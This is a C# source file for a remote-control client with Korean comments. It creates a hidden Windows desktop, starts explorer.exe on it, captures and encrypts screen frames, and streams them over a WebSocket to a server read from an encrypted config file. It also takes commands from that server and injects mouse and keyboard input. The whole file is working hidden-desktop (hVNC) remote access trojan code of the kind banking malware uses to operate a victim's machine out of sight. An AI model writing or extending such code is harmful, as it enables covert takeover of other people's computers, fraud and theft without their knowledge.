using System;
using System.Collections.Generic;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.WebSockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using RemoteShared;

namespace RemoteClient
{
    class Program
    {
        [DllImport("user32.dll")]
        static extern bool SetProcessDPIAware();
        [DllImport("user32.dll")] static extern int GetSystemMetrics(int nIndex);

        [DllImport("user32.dll", SetLastError = true)]
        static extern IntPtr CreateDesktop(string lpszDesktop, IntPtr lpszDevice, IntPtr pDevmode, int dwFlags, uint dwDesiredAccess, IntPtr lpsa);

        [DllImport("user32.dll", SetLastError = true)]
        static extern bool SetThreadDesktop(IntPtr hDesktop);

        [DllImport("user32.dll")]
        static extern bool EnumDesktopWindows(IntPtr hDesktop, EnumWindowsProc lpfn, IntPtr lParam);

        delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32.dll")]
        static extern bool IsWindowVisible(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern bool IsIconic(IntPtr hWnd);

        [DllImport("user32.dll")]
        static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);

        [DllImport("user32.dll")]
        static extern bool PrintWindow(IntPtr hwnd, IntPtr hdcBlt, uint nFlags);

        [DllImport("user32.dll")]
        static extern bool PostMessage(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll")]
        static extern bool ScreenToClient(IntPtr hWnd, ref POINT lpPoint);

        [DllImport("user32.dll")]
        static extern IntPtr ChildWindowFromPointEx(IntPtr hwndParent, POINT pt, uint uFlags);

        [DllImport("user32.dll")]
        static extern int GetWindowLong(IntPtr hWnd, int nIndex);

        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        static extern bool CreateProcess(
            string lpApplicationName, string lpCommandLine, IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes, bool bInheritHandles, uint dwCreationFlags,
            IntPtr lpEnvironment, string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation);

        [StructLayout(LayoutKind.Sequential)]
        struct RECT { public int Left, Top, Right, Bottom; }

        [StructLayout(LayoutKind.Sequential)]
        struct POINT { public int X, Y; }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Auto)]
        struct STARTUPINFO
        {
            public int cb;
            public string lpReserved, lpDesktop, lpTitle;
            public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public int dwProcessId, dwThreadId; }

        const uint GENERIC_ALL = 0x10000000;
        const uint PW_RENDERFULLCONTENT = 0x00000002;
        const int GWL_EXSTYLE = -20;
        const int WS_EX_TOOLWINDOW = 0x00000080;
        const uint CWP_SKIPINVISIBLE = 0x0001;
        const uint CWP_SKIPDISABLED = 0x0002;

        const uint WM_ACTIVATE = 0x0006;
        const uint WM_MOUSEMOVE = 0x0200;
        const uint WM_LBUTTONDOWN = 0x0201;
        const uint WM_LBUTTONUP = 0x0202;
        const uint WM_RBUTTONDOWN = 0x0204;
        const uint WM_RBUTTONUP = 0x0205;
        const uint WM_MOUSEWHEEL = 0x020A;
        const uint WM_KEYDOWN = 0x0100;
        const uint WM_KEYUP = 0x0101;
        const uint WM_CHAR = 0x0102;

        static IntPtr _hDesktop = IntPtr.Zero;
        static IntPtr _focusedHwnd = IntPtr.Zero;
        static ClientWebSocket _ws = new ClientWebSocket();
        static ClientConfig _config;
        static int _screenW = GetSystemMetrics(0);
        static int _screenH = GetSystemMetrics(1);

        static void Main(string[] args)
        {
            SetProcessDPIAware();

            string configPath = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "config.dat");
            if (!File.Exists(configPath))
            {
                Console.WriteLine("[오류] config.dat 파일이 없습니다. 서버에서 생성 후 같은 폴더에 배치하세요.");
                return;
            }

            _config = CryptoHelper.DecryptConfigFile(configPath);
            string serverUrl = $"ws://{_config.ServerIp}:{_config.ServerPort}/ws/agent";

            string desktopName = "FullRdpHiddenDesktop";
            _hDesktop = CreateDesktop(desktopName, IntPtr.Zero, IntPtr.Zero, 0, GENERIC_ALL, IntPtr.Zero);

            // 전체 Windows 데스크톱 셸(explorer.exe) 실행
            STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)), lpDesktop = desktopName };
            string explorerPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "explorer.exe");
            CreateProcess(explorerPath, null, IntPtr.Zero, IntPtr.Zero, false, 0, IntPtr.Zero, null, ref si, out _);

            ConnectAndRunAsync(serverUrl).GetAwaiter().GetResult();
        }

        static async Task ConnectAndRunAsync(string serverUrl)
        {
            await _ws.ConnectAsync(new Uri(serverUrl), CancellationToken.None);
            Console.WriteLine("전체 데스크톱 원격 세션 연결됨: " + serverUrl);

            Thread captureThread = new Thread(CaptureDesktopLoop) { IsBackground = true };
            captureThread.Start();

            byte[] buffer = new byte[16384];
            while (_ws.State == WebSocketState.Open)
            {
                var result = await _ws.ReceiveAsync(new ArraySegment<byte>(buffer), CancellationToken.None);
                if (result.MessageType == WebSocketMessageType.Close) break;

                byte[] cipherCmd = new byte[result.Count];
                Array.Copy(buffer, 0, cipherCmd, 0, result.Count);

                byte[] plainBytes = CryptoHelper.DecryptPacket(cipherCmd, _config.SessionKey);
                string cmd = Encoding.UTF8.GetString(plainBytes);
                ProcessRdpCommand(cmd);
            }
        }

        // 모든 창을 Z-Order 역순(뒤->앞)으로 합성하여 전체 모니터 화면처럼 렌더링
        static void CaptureDesktopLoop()
        {
            SetThreadDesktop(_hDesktop);
            Thread.Sleep(2500); // explorer.exe 셸 초기화 대기

            while (_ws.State == WebSocketState.Open)
            {
                List<IntPtr> windows = new List<IntPtr>();
                EnumDesktopWindows(_hDesktop, (hWnd, _) =>
                {
                    if (IsWindowVisible(hWnd) && !IsIconic(hWnd))
                    {
                        windows.Add(hWnd);
                    }
                    return true;
                }, IntPtr.Zero);

                // 가장 뒤쪽 창(바탕화면)부터 가장 앞쪽 활성 창 순서로 뒤집기
                windows.Reverse();

                using (Bitmap fullScreen = new Bitmap(_screenW, _screenH))
                using (Graphics g = Graphics.FromImage(fullScreen))
                {
                    g.Clear(Color.FromArgb(0, 120, 215)); // 기본 데스크톱 배경색

                    foreach (IntPtr hWnd in windows)
                    {
                        GetWindowRect(hWnd, out RECT r);
                        int w = r.Right - r.Left;
                        int h = r.Bottom - r.Top;
                        if (w <= 0 || h <= 0) continue;

                        using (Bitmap winBmp = new Bitmap(w, h))
                        {
                            using (Graphics wg = Graphics.FromImage(winBmp))
                            {
                                IntPtr hdc = wg.GetHdc();
                                PrintWindow(hWnd, hdc, PW_RENDERFULLCONTENT);
                                wg.ReleaseHdc(hdc);
                            }
                            g.DrawImage(winBmp, r.Left, r.Top);
                        }
                    }

                    using (MemoryStream ms = new MemoryStream())
                    {
                        fullScreen.Save(ms, ImageFormat.Jpeg);
                        byte[] encryptedFrame = CryptoHelper.EncryptPacket(ms.ToArray(), _config.SessionKey);
                        _ws.SendAsync(new ArraySegment<byte>(encryptedFrame), WebSocketMessageType.Binary, true, CancellationToken.None).Wait();
                    }
                }
                Thread.Sleep(100);
            }
        }

        // 화면 좌표 (x, y)에 있는 최상위 창 및 최하위 자식 컨트롤 탐색
        static IntPtr FindTargetControlAt(int screenX, int screenY, out POINT clientPt)
        {
            IntPtr topHwnd = IntPtr.Zero;
            EnumDesktopWindows(_hDesktop, (hWnd, _) =>
            {
                if (!IsWindowVisible(hWnd) || IsIconic(hWnd)) return true;
                GetWindowRect(hWnd, out RECT r);
                if (screenX >= r.Left && screenX <= r.Right && screenY >= r.Top && screenY <= r.Bottom)
                {
                    topHwnd = hWnd;
                    return false; // Z-Order 맨 위 창 발견 시 중단
                }
                return true;
            }, IntPtr.Zero);

            clientPt = new POINT { X = screenX, Y = screenY };
            if (topHwnd == IntPtr.Zero) return IntPtr.Zero;

            _focusedHwnd = topHwnd;
            IntPtr current = topHwnd;

            // 자식 컨트롤 계층을 끝까지 파고들어 실제 버튼/입력창/렌더러 핸들 찾기
            while (true)
            {
                POINT pt = new POINT { X = screenX, Y = screenY };
                ScreenToClient(current, ref pt);
                IntPtr child = ChildWindowFromPointEx(current, pt, CWP_SKIPINVISIBLE | CWP_SKIPDISABLED);
                if (child == IntPtr.Zero || child == current)
                {
                    clientPt = pt;
                    break;
                }
                current = child;
            }
            return current;
        }

        static void ProcessRdpCommand(string cmd)
        {
            string[] parts = cmd.Split(new[] { '|' }, 4);
            string action = parts[0];

            if ((action == "MDOWN" || action == "MUP" || action == "MMOVE") && parts.Length == 4)
            {
                int btn = int.Parse(parts[1]); // 0: 좌클릭, 2: 우클릭
                int x = int.Parse(parts[2]);
                int y = int.Parse(parts[3]);

                IntPtr target = FindTargetControlAt(x, y, out POINT pt);
                if (target == IntPtr.Zero) return;

                IntPtr lParam = (IntPtr)((pt.Y << 16) | (pt.X & 0xFFFF));
                if (action == "MDOWN")
                {
                    PostMessage(_focusedHwnd, WM_ACTIVATE, (IntPtr)1, IntPtr.Zero);
                    PostMessage(target, btn == 2 ? WM_RBUTTONDOWN : WM_LBUTTONDOWN, (IntPtr)(btn == 2 ? 2 : 1), lParam);
                }
                else if (action == "MUP")
                {
                    PostMessage(target, btn == 2 ? WM_RBUTTONUP : WM_LBUTTONUP, IntPtr.Zero, lParam);
                }
                else if (action == "MMOVE")
                {
                    PostMessage(target, WM_MOUSEMOVE, (IntPtr)(btn == 1 ? 1 : 0), lParam);
                }
            }
            else if (action == "WHEEL" && parts.Length == 4)
            {
                int delta = int.Parse(parts[1]);
                int x = int.Parse(parts[2]);
                int y = int.Parse(parts[3]);

                IntPtr target = FindTargetControlAt(x, y, out _);
                if (target != IntPtr.Zero)
                {
                    IntPtr wParam = (IntPtr)((-delta) << 16);
                    IntPtr lParam = (IntPtr)((y << 16) | (x & 0xFFFF));
                    PostMessage(target, WM_MOUSEWHEEL, wParam, lParam);
                }
            }
            else if (action == "TEXT" && parts.Length >= 2)
            {
                if (_focusedHwnd == IntPtr.Zero) return;
                foreach (char c in parts[1])
                    PostMessage(_focusedHwnd, WM_CHAR, (IntPtr)c, IntPtr.Zero);
            }
            else if (action == "KEY" && parts.Length == 2)
            {
                if (_focusedHwnd == IntPtr.Zero) return;
                int vk = int.Parse(parts[1]);
                PostMessage(_focusedHwnd, WM_KEYDOWN, (IntPtr)vk, IntPtr.Zero);
                PostMessage(_focusedHwnd, WM_KEYUP, (IntPtr)vk, IntPtr.Zero);
            }
        }
    }
}
